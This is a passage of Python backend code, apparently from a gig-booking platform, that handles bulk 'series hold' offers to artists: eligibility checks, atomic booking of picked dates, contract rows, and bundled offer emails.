                artist_id=artist_id, token=token, is_reminder=False
            )
        except Exception as _e:
            logger.error(
                f"[SERIES_HOLD] email failed rgid={recurring_group_id} "
                f"artist={artist_id}: {_e}"
            )
    return artist_id


def _list_artist_other_bookings_at_venue(db, venue_id: int, artist_id: int,
                                          exclude_recurring_group_id: str = None):
    """Return this artist's existing bookings at this venue (any date),
    EXCLUDING the given recurring_group_id. Used by the series-hold
    modal to grey out dates within the venue's freq window of a pre-
    existing one-off booking the artist already has on the calendar.

    Each entry: {gig_id, date}. Includes booked/pending-contract/
    awaiting-venue-contract/pending-venue-approval states (any state
    that holds the slot).
    """
    from sqlalchemy import text
    params = {"vid": venue_id, "aid": artist_id}
    excl = ""
    if exclude_recurring_group_id:
        excl = " AND (g.recurring_group_id IS NULL OR g.recurring_group_id != :rgid)"
        params["rgid"] = exclude_recurring_group_id
    # Jul 2026 refactor: dropped `g.artist_id = :aid` OR-leg.
    rows = db.execute(
        text(f"""SELECT DISTINCT g.id as gig_id, g.date
                FROM gigs g
                JOIN gig_slots gs ON gs.gig_id = g.id AND gs.artist_id = :aid
                WHERE g.venue_id = :vid
                  {excl}
                  AND gs.status IN ('booked','pending_contract','awaiting_venue_contract','pending_venue_approval')
                ORDER BY g.date ASC"""),
        params
    ).mappings().all()
    return [{"gig_id": r["gig_id"], "date": str(r["date"])[:10] if r["date"] else None}
            for r in rows]


def _list_series_eligible_gigs(db, recurring_group_id: str, artist_id: int):
    """Return open slots in the series this artist could book. Excludes
    slots already booked (by anyone) and slots whose artist_type +
    band_formats + styles don't match this artist (per
    _artist_matches_slot). Used by both the bundled offer email and
    the series-hold accept modal.

    Each entry: {gig_id, date, slot_id, slot_number, artist_type,
    deal_type, door_pct, guarantee_cents, pay, start_time, end_time,
    apply_override, freq_blocked, blockers}.
    `freq_blocked` flags whether picking THIS slot would violate the
    venue's frequency rule given the artist's existing other bookings
    at this venue (not other picks in the modal — that's frontend).
    """
    from sqlalchemy import text
    artist = db.execute(
        text("SELECT id, artist_type, band_formats, styles FROM artists WHERE id = :aid"),
        {"aid": artist_id}
    ).mappings().first()
    if not artist:
        return []
    slot_rows = db.execute(
        text("""SELECT gs.id as slot_id, gs.gig_id, gs.slot_number, gs.artist_type,
                       gs.band_formats, gs.styles, gs.deal_type, gs.door_pct,
                       gs.guarantee_cents, gs.pay, gs.start_time, gs.end_time,
                       gs.pay_solo, gs.pay_duo, gs.pay_trio, gs.pay_full_band,
                       COALESCE(gs.apply_override, 0) as apply_override,
                       -- `g.pay` SELECTED, aliased so it cannot be
                       -- confused with `gs.pay` above: the slot-then-gig
                       -- fallback needs BOTH, and passing the slot row as
                       -- the gig row makes the gig half a silent no-op.
                       g.pay as gig_pay,
                       g.date, g.venue_id
                FROM gig_slots gs
                JOIN gigs g ON g.id = gs.gig_id
                WHERE g.recurring_group_id = :rgid
                  AND gs.status = 'open'
                ORDER BY g.date ASC, gs.slot_number ASC"""),
        {"rgid": recurring_group_id}
    ).mappings().all()
    out = []
    for r in slot_rows:
        if not _artist_matches_slot(artist, r):
            continue
        # Display feed, so the three-state helper (2026-12-02). A
        # series offer lands on the same banner as a single one.
        eff_pay = effective_pay_or_none(db, dict(r), r["venue_id"], artist_id,
                                        gig={"pay": r["gig_pay"]})
        out.append({
            "gig_id": r["gig_id"],
            "slot_id": r["slot_id"],
            "slot_number": r["slot_number"],
            "date": str(r["date"])[:10] if r["date"] else None,
            "start_time": r["start_time"],
            "end_time": r["end_time"],
            "artist_type": r["artist_type"],
            "deal_type": r["deal_type"] or "flat",
            "door_pct": int(r["door_pct"] or 0),
            "guarantee_cents": int(r["guarantee_cents"] or 0),
            # `float(eff_pay or 0)` was here, which put the collapse
            # back one line after the helper stopped making it.
            "pay": (None if eff_pay is None else float(eff_pay)),
            "apply_override": bool(int(r["apply_override"] or 0)),
        })
    return out


def respond_to_series_hold_offer(db, token: str, action: str,
                                  slot_picks: Optional[list] = None,
                                  signature_name: Optional[str] = None,
                                  signature_ip: Optional[str] = None,
                                  decline_reason: Optional[str] = None):
    """Bulk-book or decline a series hold offer via its shared token.

    action='accept': slot_picks = [{gig_id, slot_id}, ...]. Books each
        atomically (contracts created if venue requires). Unselected
        eligible dates get marked declined on this artist's behalf.
        Advances the series rotation for this artist_type bucket.
    action='decline': marks every row this artist owns in the series
        as declined. Advances the bucket.

    Returns {ok, message, booked_count?, contract_status?}.
    """
    from sqlalchemy import text
    rows = db.execute(
        text("""SELECT wl.id as wl_id, wl.gig_id, wl.artist_id,
                       wl.offer_expires_at, wl.offer_declined,
                       g.recurring_group_id
                FROM gig_waitlist wl
                JOIN gigs g ON g.id = wl.gig_id
                WHERE wl.offer_token = :tok AND wl.source = 'hold'"""),
        {"tok": token}
    ).mappings().all()
    if not rows:
        return {"ok": False, "message": "Offer not found."}
    # Sanity: all rows should belong to the same artist + series
    artist_id = rows[0]["artist_id"]
    rgid = rows[0]["recurring_group_id"]
    if not rgid:
        return {"ok": False, "message": "Token doesn't belong to a series hold."}
    # Already-responded short-circuit. Series rows are stamped together,
    # so checking the first row's offer_declined flag is enough.
    if int(rows[0]["offer_declined"] or 0) == 1:
        return {"ok": False, "message": "This offer has already been responded to."}
    # Expiry check — pick the latest offer_expires_at; if past, decline.
    from datetime import datetime as _dt
    try:
        max_exp = max(
            _dt.strptime(str(r["offer_expires_at"]).replace("T", " ").split(".")[0],
                         "%Y-%m-%d %H:%M:%S")
            for r in rows if r["offer_expires_at"]
        )
        if _dt.utcnow() > max_exp:
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1
                        WHERE offer_token = :tok"""),
                {"tok": token}
            )
            db.commit()
            # #15 audit fix + YELLOW #2: series-aware venue notification
            # so the email says "the series of N dates" not "the gig on D".
            try:
                _notify_venue_decline_series(db, recurring_group_id=rgid,
                                              artist_id=artist_id, reason="expired")
            except Exception as _ne:
                logger.warning(f"[SERIES_HOLD] expiry notify-venue failed: {_ne}")
            _advance_series_bucket_for_artist(db, rgid, artist_id)
            return {"ok": False, "message": "This offer has expired."}
    except Exception:
        pass

    if action == "decline":
        # The act's own words, same rule as the per-gig door: optional,
        # trimmed and capped HERE because this is the one place every
        # series decline passes through.
        _note = (str(decline_reason or "").strip() or None)
        if _note and len(_note) > DECLINE_REASON_MAX:
            _note = _note[:DECLINE_REASON_MAX].rstrip() + "\u2026"
        try:
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1,
                            offer_expires_at = CURRENT_TIMESTAMP,
                            decline_reason = :why
                        WHERE offer_token = :tok"""),
                {"tok": token, "why": _note}
            )
        except Exception as _dre:
            # Losing the note must never cost the decline -- see the
            # per-gig branch.
            logger.warning("[SERIES_HOLD] decline_reason not stored: %s", _dre)
            db.rollback()
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1,
                            offer_expires_at = CURRENT_TIMESTAMP
                        WHERE offer_token = :tok"""),
                {"tok": token}
            )
            _note = None
        db.commit()
        # #14 + YELLOW #2 audit: series-aware venue notification.
        try:
            _notify_venue_decline_series(db, recurring_group_id=rgid,
                                          artist_id=artist_id,
                                          reason="declined",
                                          artist_note=_note)
        except Exception as _ne:
            logger.warning(f"[SERIES_HOLD] decline notify-venue failed: {_ne}")
        _advance_series_bucket_for_artist(db, rgid, artist_id)
        return {"ok": True, "message": "Thanks — we've let the venue know.",
                "booked_count": 0}

    if action != "accept":
        return {"ok": False, "message": "Unknown action."}

    picks = slot_picks or []
    if not picks:
        return {"ok": False, "message": "Pick at least one date or hit Decline All."}

    # Validate every pick is in this artist's eligible set
    eligible = {(int(e["gig_id"]), int(e["slot_id"]))
                for e in _list_series_eligible_gigs(db, rgid, artist_id)}
    invalid = [(p.get("gig_id"), p.get("slot_id")) for p in picks
               if (int(p.get("gig_id") or 0), int(p.get("slot_id") or 0)) not in eligible]
    if invalid:
        return {"ok": False,
                "message": "Some picks are no longer available — please refresh and try again."}

    # Per-pick frequency / overlap gates. We accept whatever frontend
    # selected but the per-slot booking gates fire downstream too.
    booked_ids = []
    failed = []
    venue_requires_contract = False
    try:
        from sqlalchemy import text as _t
        # Just need a venue from one of the gigs.
        any_gig = db.execute(
            _t("SELECT venue_id FROM gigs WHERE recurring_group_id = :rgid LIMIT 1"),
            {"rgid": rgid}
        ).mappings().first()
        if any_gig:
            vc = db.execute(
                _t("""SELECT 1 FROM venue_contracts
                      WHERE venue_id = :vid AND is_active = 1 AND require_for_booking = 1
                      LIMIT 1"""),
                {"vid": any_gig["venue_id"]}
            ).first()
            venue_requires_contract = bool(vc)
    except Exception:
        pass

    if venue_requires_contract and not signature_name:
        return {"ok": False,
                "message": "Signature required — venue contract on booking.",
                "needs_signature": True,
                "picks": picks}

    # ATOMIC LOOP (Jul 2026 audit RED #5+#6): book each pick by writing
    # ONLY the slot UPDATE + gig_contracts row + gigs.status promotion
    # inside the loop. NO transaction creation, NO emails, NO
    # notifications inside the helper — those would commit before
    # later picks succeeded, breaking atomicity. Collect post-commit
    # actions; replay them after one final db.commit() succeeds.
    post_actions = []
    try:
        for p in picks:
            _gid = int(p["gig_id"]); _sid = int(p["slot_id"])
            ok, msg, action = _book_one_series_pick(
                db, gig_id=_gid, slot_id=_sid, artist_id=artist_id,
                signature_name=signature_name, signature_ip=signature_ip,
                rgid=rgid, already_booked_in_batch=[a[0] for a in booked_ids],
            )
            if not ok:
                raise RuntimeError(f"Booking failed for gig {_gid} slot {_sid}: {msg}")
            booked_ids.append((_gid, _sid))
            if action:
                post_actions.append(action)
        # Mark unselected eligible dates as declined for THIS artist —
        # they're saying "I'll do these but not those."
        picked_set = {(g, s) for g, s in booked_ids}
        for e in eligible:
            if e in picked_set:
                continue
            db.execute(
                text("""UPDATE gig_waitlist SET offer_declined = 1,
                            offer_expires_at = CURRENT_TIMESTAMP
                        WHERE gig_id = :gid AND artist_id = :aid AND source = 'hold'"""),
                {"gid": e[0], "aid": artist_id}
            )
        # Mark this artist's offer rows as consumed (the booked ones
        # are still source='hold' but their slot is booked — keep them
        # for audit but flip offer_declined to clear the in-flight check)
        db.execute(
            text("""UPDATE gig_waitlist SET offer_declined = 1
                    WHERE offer_token = :tok"""),
            {"tok": token}
        )
        db.commit()
    except Exception as e:
        db.rollback()
        logger.error(f"[SERIES_HOLD] bulk-book failed token={token[:8]}: {e}")
        return {"ok": False, "message": str(e)}

    # ── POST-COMMIT: only fires when EVERY pick succeeded ──────────────
    # Transactions, emails, and notifications fan out here so a mid-loop
    # failure can't leave orphan transactions / sent emails / activity-
    # center entries for picks that got rolled back.
    for action in post_actions:
        _gid = action["gig_id"]; _sid = action["slot_id"]
        pay = action["pay"]; gdate = action["gig_date"]; vid = action["venue_id"]
        ctype = action["mode"]  # 'no_contract' | 'contract'
        if ctype == "no_contract":
            # Money trail
            try:
                from backend.routes.gigs import _create_booking_transaction
                _create_booking_transaction(db, _gid, vid, artist_id, pay, gdate, slot_id=_sid)
            except Exception as _txe:
                logger.error(f"[SERIES_HOLD] _create_booking_transaction failed gig={_gid} slot={_sid}: {_txe}")
            # Booking confirmation emails
            try:
                from backend.services.email_dispatch import send_booking_emails
                send_booking_emails(db, _gid, slot_id=_sid)
            except Exception as _ee:
                logger.warning(f"[SERIES_HOLD] booking email failed gig={_gid} slot={_sid}: {_ee}")
            # Activity Center
            try:
                from backend.services.notification_service import notify_gig_booked
                _v = db.execute(text("SELECT venue_name FROM venues WHERE id = :vid"), {"vid": vid}).scalar() or ""
                _a = db.execute(text("SELECT name FROM artists WHERE id = :aid"), {"aid": artist_id}).scalar() or ""
                notify_gig_booked(db, {
                    "venue_name": _v, "artist_name": _a,
                    "date": gdate, "start_time": action.get("start_time"),
                }, _gid, vid, artist_id)
            except Exception as _ne:
                logger.warning(f"[SERIES_HOLD] activity notify failed gig={_gid}: {_ne}")
        elif ctype == "contract":
            # Artist signed; venue needs to countersign. RED #3 fix:
            # fire contract-sign emails + activity notifications so the
            # venue knows there's a contract waiting.
            try:
                from backend.routes.contracts import _create_booking_notifications
                _create_booking_notifications(db, _gid, vid, artist_id, "artist_signed")
            except Exception as _ne:
                logger.warning(f"[SERIES_HOLD] contract notify failed gig={_gid}: {_ne}")
            try:
                from backend.services.email_dispatch import send_contract_sign_email
                send_contract_sign_email(db, vid, artist_id, _gid, gdate)
            except Exception as _ee:
                logger.warning(f"[SERIES_HOLD] contract sign email failed gig={_gid}: {_ee}")

    # Advance the bucket
    _advance_series_bucket_for_artist(db, rgid, artist_id)
    return {"ok": True,
            "booked_count": len(booked_ids),
            "message": f"Booked {len(booked_ids)} gig(s). The venue will be notified."}


def _book_one_series_pick(db, gig_id: int, slot_id: int, artist_id: int,
                           signature_name: Optional[str], signature_ip: Optional[str],
                           rgid: str,
                           already_booked_in_batch: Optional[list] = None):
    """Book a single (gig, slot) for an artist as part of a series-hold
    accept (Jul 2026 final audit pass — atomic loop).

    Performs ONLY the database state changes that need to be inside the
    atomic transaction: slot UPDATE, contract row INSERT, gig.status
    promotion. Does NOT call _create_booking_transaction, send emails,
    or fire notifications — those are post-commit actions returned in
    the third tuple slot so the caller can replay them only if the
    whole loop commits.

    Returns (ok: bool, message: str, post_action: dict | None).
    post_action is None when no follow-up is needed (e.g. failure).
    """
    from sqlalchemy import text
    from datetime import datetime as _dt, timedelta as _td
    # Re-check slot is still open + matches artist (defensive, the
    # eligible-set check in respond_to_series_hold_offer already runs
    # but races happen).
    slot = db.execute(
        text("""SELECT id, status, gig_id, artist_type, band_formats, styles,
                       pay, deal_type, door_pct, guarantee_cents,
                       pay_solo, pay_duo, pay_trio, pay_full_band,
                       COALESCE(apply_override, 0) as apply_override,
                       start_time, end_time
                FROM gig_slots WHERE id = :sid AND gig_id = :gid"""),
        {"sid": slot_id, "gid": gig_id}
    ).mappings().first()
    if not slot:
        return False, "Slot not found.", None
    if slot["status"] != "open":
        return False, "Slot was just taken — please refresh.", None
    artist = db.execute(
        text("SELECT id, artist_type, band_formats, styles, user_id FROM artists WHERE id = :aid"),
        {"aid": artist_id}
    ).mappings().first()
    if not artist:
        return False, "Artist not found.", None
    if not _artist_matches_slot(artist, slot):
        return False, "Artist doesn't match the slot's type.", None

    gig = db.execute(
        text("SELECT id, venue_id, date, start_time, end_time, frequency_exempt, pay FROM gigs WHERE id = :gid"),
        {"gid": gig_id}
    ).mappings().first()
    if not gig:
        return False, "Gig not found.", None

    # Contract requirement check (#6 audit fix: refuse pdf-based types)
    vc_row = db.execute(
        text("""SELECT id, contract_type, require_for_booking
                FROM venue_contracts
                WHERE venue_id = :vid AND is_active = 1
                ORDER BY id DESC LIMIT 1"""),
        {"vid": gig["venue_id"]}
    ).mappings().first()
    requires_contract = bool(vc_row and vc_row.get("require_for_booking"))
    contract_type = (vc_row["contract_type"] if vc_row else None) or "auto_generated"
    if requires_contract and contract_type in ("pdf_upload", "per_gig_pdf"):
        return False, (
            "This venue requires a PDF contract that can't be batch-signed. "
            "Please open the individual gig and use its Book button to download "
            "and sign the PDF for each date."
        ), None
    if requires_contract and not signature_name:
        return False, "Signature required.", None

    # #4 audit fix: per-gig dedupe — artist can't already have another
    # slot in-flight on this gig (per book_slot:4626-4633 rule).
    # Includes the batch context: a prior pick in THIS loop iteration
    # has already booked another slot on this gig.
    if (already_booked_in_batch or []) and gig_id in (already_booked_in_batch or []):
        return False, "Already picked another slot on this gig in this batch — one slot per artist per gig.", None
    existing = db.execute(
        text("""SELECT id FROM gig_slots
                WHERE gig_id = :gid AND artist_id = :aid AND id != :sid
                  AND status IN ('booked','pending_venue_approval','pending_contract','awaiting_venue_contract')"""),
        {"gid": gig_id, "aid": artist_id, "sid": slot_id}
    ).first()
    if existing:
        return False, "Already booked on a different slot of this gig — only one slot per artist per gig.", None

    # Pre-book gates. YELLOW #6 audit fix: skip _run_prebooking_checks
    # because its frequency-check inside the loop would block pick N+1
    # against pick N just inserted. The modal's frequency-greying logic
    # (and the existing-bookings check in get_series_hold_offer) is the
    # source of truth here. We still run the OTHER gates individually:
    # ban / W-9 / blackout / time-overlap — they're per-pick correct
    # and don't depend on within-batch state.
    try:
        # Ban check -- one gate; see services/venue_bans.
        from backend.services.venue_bans import is_banned as _is_banned
        if _is_banned(db, gig["venue_id"], artist_id):
            return False, "You are not permitted to book at this venue.", None
        # W-9 if required by venue (calendar-year)
        _w9 = db.execute(
            text("SELECT require_w9 FROM venue_tax_settings WHERE venue_id = :vid"),
            {"vid": gig["venue_id"]}
        ).first()
        if _w9 and _w9[0]:
            from backend.utils import get_venue_timezone as _gvt
            _cy = _dt.now(_gvt(db, gig["venue_id"])).year
            _w9r = db.execute(
                text("SELECT tax_year FROM w9_forms WHERE entity_type='artist' AND entity_id=:aid ORDER BY tax_year DESC LIMIT 1"),
                {"aid": artist_id}
            ).first()
            if not _w9r or _w9r[0] < _cy:
                return False, "This venue requires an up-to-date W-9 on file before booking.", None
        # (2026-10-05) Artist blackout gate removed; see the note in the accept
        # path above. An offer is still skipped when NO member is free — that
        # one is handled where offers are selected, not here.
        # Cross-venue time overlap
        from backend.routes.gigs import _enforce_no_artist_time_overlap as _overlap
        _overlap(db, artist_id, gig_id, gig["venue_id"], str(gig["date"])[:10],
                 slot.get("start_time"), slot.get("end_time"))
    except Exception as _ge:
        _msg = getattr(_ge, "detail", None) or str(_ge)
        return False, f"{_msg}", None

    # YELLOW #5 audit fix: HARD-BLOCK on missing Stripe Connect.
    # Without it the slot books but the payout will never transfer.
    # Test Mode removed (Jul 1 2026): hard-blocks unconditionally.
    try:
        stripe_ok = db.execute(
            text("""SELECT stripe_connect_onboarding_complete
                    FROM entity_payment_settings
                    WHERE entity_type='artist' AND entity_id=:aid"""),
            {"aid": artist_id}
        ).scalar()
        if not stripe_ok:
            return False, ("Your payout account isn't set up yet — connect Stripe in your "
                           "settings before accepting this offer."), None
    except Exception:
        pass

    # #22 audit fix: write BOTH guarantee_cents and pay for door deals
    # so _create_booking_transaction's door-deal branch picks up the
    # override. Mirror legacy respond_to_hold_offer pattern (gig_hold.py:472-478).
    eff_pay = _effective_pay_for_artist(db, dict(slot), gig["venue_id"], artist_id)
    is_door = (slot.get("deal_type") or "flat").lower() == "door"
    if is_door and int(slot.get("apply_override") or 0) == 1:
        # Door + opted-in override: bump guarantee_cents to override floor.
        eff_g = int(round(float(eff_pay or 0) * 100))
        slot_update_sql = """UPDATE gig_slots
                             SET artist_id = :aid, status = :sst, pay = :pay,
                                 guarantee_cents = :gc
                             WHERE id = :sid AND status = 'open'"""
        slot_params_extra = {"gc": eff_g}
    else:
        slot_update_sql = """UPDATE gig_slots
                             SET artist_id = :aid, status = :sst, pay = :pay
                             WHERE id = :sid AND status = 'open'"""
        slot_params_extra = {}

    new_status = "awaiting_venue_contract" if requires_contract else "booked"
    _res = db.execute(
        text(slot_update_sql),
        {"aid": artist_id, "sst": new_status, "pay": float(eff_pay or 0),
         "sid": slot_id, **slot_params_extra}
    )
    # If the WHERE status='open' guard didn't match, someone else grabbed
    # this slot in the racewindow — bail. (M from the audit.)
    if (_res.rowcount or 0) == 0:
        # Helper contract is (ok, msg, post_action); caller unpacks 3-tuple.
        return False, "Slot was just taken — please refresh.", None

    # YELLOW #1 audit fix: clear ancillary state on the parent gig
    # (radius_blast_token, last_cancelled_artist_id) so a pre-hold
    # blast doesn't leak into this booking.
    db.execute(
        text("""UPDATE gigs
                SET radius_blast_token = NULL,
                    last_cancelled_artist_id = NULL
                WHERE id = :gid"""),
        {"gid": gig_id}
    )

    # Insert contract row if needed (auto_generated path).
    # RED #1, #2 audit fixes: pass correct venue_id + slot_id to
    # generate_auto_contract, stamp hold_expires_at (48h countersign
    # deadline mirroring the canonical per-gig flow), and set the gig-
    # level contract_hold_artist_id / contract_hold_expires_at so the
    # expired-holds sweep can reap stalled contracts.
    if requires_contract:
        try:
            from backend.routes.contracts import generate_auto_contract
            body = generate_auto_contract(db, gig_id, gig["venue_id"], artist_id, slot_id=slot_id)
        except Exception as _ge:
            logger.warning(f"[SERIES_HOLD] generate_auto_contract failed gig={gig_id}: {_ge}")
            body = ""
        countersign_deadline = (_dt.utcnow() + _td(hours=48)).strftime("%Y-%m-%d %H:%M:%S")
        db.execute(
            text("""INSERT INTO gig_contracts
                      (gig_id, venue_contract_id, venue_id, artist_id, contract_type,
                       rendered_body, status, artist_signature_name,
                       artist_signature_date, artist_signature_ip,
                       hold_expires_at, created_at)
                    VALUES
                      (:gid, :vcid, :vid, :aid, :ct, :body, 'artist_signed',
                       :sig, CURRENT_TIMESTAMP, :ip, :hexp, CURRENT_TIMESTAMP)"""),
            {"gid": gig_id, "vcid": (vc_row["id"] if vc_row else None),
             "vid": gig["venue_id"], "aid": artist_id,
             "ct": contract_type, "body": body,
             "sig": signature_name, "ip": signature_ip or "",
             "hexp": countersign_deadline}
        )
        # Also set the gig-level contract hold so the canonical
        # _cleanup_expired_holds_impl can reap the booking if the venue
        # ignores the countersign emails for 48h.
        db.execute(
            text("""UPDATE gigs
                    SET contract_hold_artist_id = :aid,
                        contract_hold_expires_at = :hexp
                    WHERE id = :gid"""),
            {"aid": artist_id, "hexp": countersign_deadline, "gid": gig_id}
        )

    # gig.status promotion. Only flip if all slots are no longer 'open'.
    remaining_open = db.execute(
        text("SELECT COUNT(*) FROM gig_slots WHERE gig_id = :gid AND status = 'open'"),
        {"gid": gig_id}
    ).scalar() or 0
    if remaining_open == 0:
        # Promote to booked (or awaiting_venue_contract if any slot
        # is still mid-contract).
        any_pending = db.execute(
            text("""SELECT 1 FROM gig_slots
                    WHERE gig_id = :gid
                      AND status IN ('pending_contract','awaiting_venue_contract','pending_venue_approval')
                    LIMIT 1"""),
            {"gid": gig_id}
        ).first()
        new_gig_status = "awaiting_venue_contract" if any_pending else "booked"
        # #9 audit fix: clear hold_status when the gig is fully done
        # so the scheduler stops scanning it + venue banner stops
        # showing it as "still on hold".
        db.execute(
            text("""UPDATE gigs SET status = :s, hold_status = NULL
                    WHERE id = :gid"""),
            {"s": new_gig_status, "gid": gig_id}
        )
    elif requires_contract:
        # Multi-slot, this slot is mid-contract — bump gig.status from
        # 'open' to 'awaiting_venue_contract' so other state machines
        # see the in-flight contract.
        db.execute(
            text("""UPDATE gigs SET status = 'awaiting_venue_contract'
                    WHERE id = :gid AND status = 'open'"""),
            {"gid": gig_id}
        )

    # Build the post-commit action descriptor. The caller fires
    # transactions, emails, and notifications AFTER the whole loop
    # commits — preserving atomicity if a later pick fails.
    post_action = {
        "mode": "contract" if requires_contract else "no_contract",
        "gig_id": gig_id, "slot_id": slot_id,
        "venue_id": gig["venue_id"],
        "pay": float(eff_pay or gig.get("pay") or 0),
        "gig_date": str(gig["date"])[:10] if gig.get("date") else "",
        "start_time": slot.get("start_time") or gig.get("start_time"),
    }
    msg = "Booked pending venue countersign." if requires_contract else "Booked."
    return True, msg, post_action


def _advance_series_bucket_for_artist(db, recurring_group_id: str, artist_id: int):
    """After an artist responds (accept-some / decline-all / expiry),
    find their artist_type and fire the next offer for that bucket
    in the series. Parallel buckets are untouched."""
    from sqlalchemy import text
    artist = db.execute(
        text("SELECT artist_type FROM artists WHERE id = :aid"),
        {"aid": artist_id}
    ).mappings().first()
    if not artist or not artist.get("artist_type"):
        return
    _send_next_series_offer_for_type(db, recurring_group_id, artist["artist_type"])


def _send_series_hold_offer_email(db, recurring_group_id: str, artist_id: int,
                                   token: str, is_reminder: bool = False):
    """Send ONE bundled offer email to an artist with every eligible
    gig in the series listed. Fans out to artist entity_users (mirror
    of the per-gig _send_hold_offer_email).
    """
    from sqlalchemy import text
    artist = db.execute(
        text("""SELECT a.name, u.email FROM artists a
                LEFT JOIN users u ON u.id = a.user_id WHERE a.id = :aid"""),
        {"aid": artist_id}
    ).mappings().first()
    if not artist or not artist.get("email"):
        logger.warning(f"[SERIES_HOLD] no email on file for artist={artist_id}")
        return
    # Eligible gigs (open slots matching this artist)
    eligible = _list_series_eligible_gigs(db, recurring_group_id, artist_id)
    if not eligible:
        # No matching slots in the series — auto-decline + advance bucket.
        logger.warning(
            f"[SERIES_HOLD] rgid={recurring_group_id} artist={artist_id} "
            f"has no eligible gigs — auto-declining + advancing"
        )
        db.execute(
            text("""UPDATE gig_waitlist SET offer_declined = 1
                    WHERE offer_token = :tok"""),
            {"tok": token}
        )
        db.commit()
        _advance_series_bucket_for_artist(db, recurring_group_id, artist_id)
        return
    # Venue + series metadata
    any_gig = eligible[0]
    venue_row = db.execute(
        text("""SELECT v.id, v.venue_name, v.user_id FROM venues v
                JOIN gigs g ON g.venue_id = v.id
                WHERE g.recurring_group_id = :rgid LIMIT 1"""),
        {"rgid": recurring_group_id}
    ).mappings().first()
    venue_name = (venue_row or {}).get("venue_name") or "the venue"
    # Build slot rows HTML
    base_url = "https://gigsfill.com"
    pick_url = f"{base_url}/series-hold/respond/{token}"
    decline_url = f"{base_url}/series-hold/decline/{token}"
    rows_html = ""
    for s in eligible:
        time_str = f"{_fmt_time(s['start_time'])} – {_fmt_time(s['end_time'])}"
        _pay_val = float(s["pay"] or 0)
        _pay_str = f"${int(_pay_val)}" if _pay_val == int(_pay_val) else f"${_pay_val:.2f}"
        if (s.get("deal_type") or "flat").lower() == "door":
            pay_lbl = f"{_pay_str} + {s['door_pct']}% door"
        else:
            pay_lbl = _pay_str
        # Tight rows (Jul 2026): minimal vertical padding + horizontal
        # gap between columns so the table sits compact and the columns
        # don't span full email width. white-space:nowrap keeps cells
        # from wrapping into the next row's lane.
        rows_html += (
            f'<tr><td style="padding:3px 16px 3px 0;font-size:14px;color:#6b7280;white-space:nowrap;">{s["date"]}</td>'
            f'<td style="padding:3px 16px 3px 0;font-size:14px;color:#111827;font-weight:500;white-space:nowrap;">{time_str}</td>'
            f'<td style="padding:3px 0;font-size:14px;color:#059669;font-weight:600;text-align:right;white-space:nowrap;">{pay_lbl}</td></tr>'
        )
    # Venue freq for context line
    freq_days_row = db.execute(
        text("SELECT artist_frequency_days FROM venues WHERE id = :vid"),
        {"vid": (venue_row or {}).get("id")}
    ).mappings().first() if venue_row else None
    freq_days = int((freq_days_row or {}).get("artist_frequency_days") or 0)
    freq_note = (
        f"This venue's frequency rule is {freq_days} days between your bookings — "
        f"the booking page will grey out dates that conflict as you pick."
    ) if freq_days > 0 else "The booking page will grey out dates that conflict as you pick."
    # How long these offers are open. The ROW's own two timestamps first,
    # the series' stored setting only as the fallback -- 2026-11-25, the
    # same correction as the per-gig sender: a window chosen per send
    # lives in `offer_expires_at`, not in `gigs.hold_offer_window_hours`.
    # The old code read the column alone and called a 7-day offer
    # "1 day"; and its own arithmetic called 24 hours "1 day" (`_win_hrs
    # >= 48` is the plural test, so 24 came out as "1 day" where every
    # other surface says "24 hours").
    _win_hrs = None
    try:
        _rw = db.execute(
            text("""SELECT offer_sent_at, offer_expires_at
                    FROM gig_waitlist WHERE offer_token = :t LIMIT 1"""),
            {"t": token}
        ).mappings().first()
        if _rw:
            from datetime import datetime as _dtw
            def _nu(v):
                try:
                    return _dtw.strptime(
                        str(v).replace("T", " ").split(".")[0].split("+")[0].strip(),
                        "%Y-%m-%d %H:%M:%S")
                except Exception:
                    return None
            _a, _b = _nu(_rw["offer_sent_at"]), _nu(_rw["offer_expires_at"])
            if _a and _b and _b > _a:
                _win_hrs = (_b - _a).total_seconds() / 3600.0
    except Exception:
        _win_hrs = None
    if _win_hrs is None:
        try:
            _wh = db.execute(
                text("""SELECT MAX(hold_offer_window_hours) as h
                        FROM gigs WHERE recurring_group_id = :rgid"""),
                {"rgid": recurring_group_id}
            ).scalar()
            if _wh: _win_hrs = int(_wh)
        except Exception:
            pass
    _win_label = _window_label(_win_hrs if _win_hrs is not None else 24)
    vars_dict = {
        "artist_name": artist["name"] or "there",
        "venue_name": venue_name,
        "gig_count": str(len(eligible)),
        "rows_html": rows_html,
        "pick_url": pick_url,
        "decline_url": decline_url,
        "freq_note": freq_note,
        "window_label": _win_label,
    }
    # 2026-08-12: same venue-detail treatment as _send_hold_offer_email.
    # Series offers were the same bare "venue + dates" shape; artist
    # deserves the full rig/logistics context to decide across N dates.
    # Notes come from any one gig in the series (they all share the
    # same venue and typically the same notes for recurring shows).
    try:
        from backend.services.email_dispatch import _fetch_venue_detail_vars
        _vid = (venue_row or {}).get("id")
        if _vid:
            _series_notes = (any_gig or {}).get("notes") or ""
            _vv = _fetch_venue_detail_vars(
                db, _vid, gig_notes=_series_notes,
                gig_id=(any_gig or {}).get('id'))
            if _vv:
                vars_dict.update(_vv)
    except Exception as _sve:
        logger.warning(f"[SERIES_HOLD] venue-detail lookup failed rgid={recurring_group_id}: {_sve}")
    template_key = "hold_series_offer_artist"
    # Fan out to every artist entity user.
    try:
        from backend.utils import get_all_entity_users as _gaeu
        users = _gaeu(db, "artist", artist_id) or []
        emails = sorted({u["email"] for u in users if u.get("email")})
    except Exception:
        emails = []
    if not emails:
        emails = [artist["email"]]
    for to in emails:
        # ARTIST-facing, same as the single-night offer above.
        _dispatch_template(db, to_email=to, template_key=template_key,
                           vars=vars_dict,
                           venue_id=(venue_row or {}).get("id"))
    # Activity Center notification
    if not is_reminder:
        try:
            # No `gig_id`: a series offer is one token across every
            # eligible night, so stamping one of them would point the
            # Respond link at a single date the act was never offered
            # on its own. The act and the venue are still named.
            _s_act = artist["name"] or "Your act"
            _create_artist_notification(
                db, artist_id,
                f"{_s_act} — series offer from {venue_name}, "
                f"{len(eligible)} dates",
                f"{_s_act} has {_win_label} to pick dates from "
                f"{venue_name}'s series offer.",
                venue_id=(venue_row or {}).get("id"),
            )
        except Exception:
            pass
